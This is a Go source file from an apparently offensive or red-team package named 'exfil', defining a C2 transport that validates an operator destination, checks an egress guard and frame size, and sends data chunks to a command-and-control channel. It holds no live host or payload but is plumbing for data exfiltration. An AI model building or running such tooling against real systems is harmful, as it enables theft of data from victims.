package exfil

import (
	"context"
	"errors"
)

type C2Packet struct {
	SessionID     string
	DestinationID string
	JobID         string
	ChunkIndex    int
	Frame         []byte
}

type C2Response struct {
	Accepted bool
}

type C2Sender interface {
	SendC2(ctx context.Context, req C2Packet) (C2Response, error)
}

type C2Transport struct {
	Guard  EgressGuard
	Sender C2Sender
}

func NewC2Transport(guard EgressGuard, sender C2Sender) (*C2Transport, error) {
	if guard == nil || sender == nil {
		return nil, errors.New("exfil: C2 transport requires guard and sender")
	}
	return &C2Transport{Guard: guard, Sender: sender}, nil
}

func (t *C2Transport) Send(ctx context.Context, dest OperatorDestination, jobID string, chunkIndex int, frame []byte) error {
	if t == nil || t.Guard == nil || t.Sender == nil {
		return errors.New("exfil: C2 transport is not configured")
	}
	if err := checkEgressGuard(ctx, t.Guard); err != nil {
		return err
	}
	if dest.Channel != ChannelC2 {
		return ErrDestinationUnknown
	}
	if err := dest.Validate(); err != nil {
		return err
	}
	if len(frame) == 0 || len(frame) > maxTransferFrameBytes {
		return ErrExfilSize
	}
	resp, err := t.Sender.SendC2(ctx, C2Packet{
		SessionID: dest.C2SessionID, DestinationID: dest.ID, JobID: jobID,
		ChunkIndex: chunkIndex, Frame: frame,
	})
	if err != nil {
		return err
	}
	if !resp.Accepted {
		return ErrTransportStatus
	}
	return nil
}
